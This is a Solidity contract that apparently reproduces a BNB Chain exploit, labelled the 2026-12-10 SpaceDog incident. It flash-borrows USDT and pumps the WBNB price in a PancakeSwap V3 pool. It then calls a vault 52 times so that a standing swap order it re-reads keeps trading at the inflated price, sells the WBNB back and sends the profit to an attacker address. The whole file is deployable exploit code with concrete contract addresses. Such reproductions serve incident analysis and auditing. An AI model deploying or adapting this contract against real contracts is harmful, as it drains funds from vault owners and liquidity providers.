// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.27;

// Playground reproduction of the 2026-12-10 SpaceDog incident (BNB Chain).
// Same call path as the Foundry suite, cheat-free: the Exploit starts with nothing,
// the flash loan supplies all working capital, and whatever USDT is left after the
// loan is repaid is the profit — transferred to the attacker EOA at the end.
//
// The SpaceDog vault carries a standing order to swap one SPCXB (minimum out 2 wei).
// Calling it with empty calldata makes it swap 1 SPCXB through PancakeSwap V3 along
// SPCXB -> USDT -> WBNB; the order is read again, not consumed, so the call repeats
// until the vault's SPCXB runs out. The attacker first pushes WBNB's price up, so each
// vault swap buys WBNB dear and leaves its USDT in the pool, then sells the WBNB back
// and scoops that USDT.

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IMoolah {
    function flashLoan(address token, uint256 assets, bytes calldata data) external;
}

interface ISwapRouter {
    struct ExactInputSingleParams {
        address tokenIn;
        address tokenOut;
        uint24 fee;
        address recipient;
        uint256 deadline;
        uint256 amountIn;
        uint256 amountOutMinimum;
        uint160 sqrtPriceLimitX96;
    }

    function exactInputSingle(ExactInputSingleParams calldata) external payable returns (uint256);
}

contract Exploit {
    IERC20 constant USDT = IERC20(0x55d398326f99059fF775485246999027B3197955);
    IERC20 constant WBNB = IERC20(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
    IERC20 constant SPCXB = IERC20(0xbe9D156892E55e7154BcD3cB0FEA677F9D3103E1);
    IMoolah constant MOOLAH = IMoolah(0x8F73b65B4caAf64FBA2aF91cC5D4a2A1318E5D8C);
    ISwapRouter constant ROUTER = ISwapRouter(0x1b81D678ffb9C0263b24A97847620C99d213eB14);
    address constant VAULT = 0xCC1e0d026fBdd2AEaD60b7aC0A89253251285CCf;
    address constant ATTACKER = 0x1111111111111111111111111111111111111111;

    uint256 constant LOAN = 200_000 ether;
    uint256 constant CALLS = 52;

    function run() external payable {
        USDT.approve(address(MOOLAH), type(uint256).max);
        // Flash-borrow 200,000 USDT; the whole attack runs inside the callback.
        MOOLAH.flashLoan(address(USDT), LOAN, "");
        // The loan is repaid; the leftover USDT is the profit.
        USDT.transfer(ATTACKER, USDT.balanceOf(address(this)));
    }

    function onMoolahFlashLoan(uint256, bytes calldata) external {
        USDT.approve(address(ROUTER), type(uint256).max);
        WBNB.approve(address(ROUTER), type(uint256).max);

        // 1. Push the WBNB price up in the USDT/WBNB 0.25% pool.
        swap(address(USDT), address(WBNB), LOAN);

        // 2. Each empty call makes the vault re-run its standing order: sell 1 SPCXB for
        //    USDT and buy WBNB with it, at the pushed price. 52 calls drain 52 SPCXB.
        for (uint256 i = 0; i < CALLS; i++) {
            (bool ok,) = VAULT.call("");
            require(ok, "vault call failed");
        }

        // 3. Sell the WBNB back; the pool pays out the USDT the vault's swaps left in it.
        swap(address(WBNB), address(USDT), WBNB.balanceOf(address(this)));
    }

    function swap(address from, address to, uint256 amount) internal {
        ROUTER.exactInputSingle(
            ISwapRouter.ExactInputSingleParams(from, to, 2500, address(this), block.timestamp, amount, 0, 0)
        );
    }
}
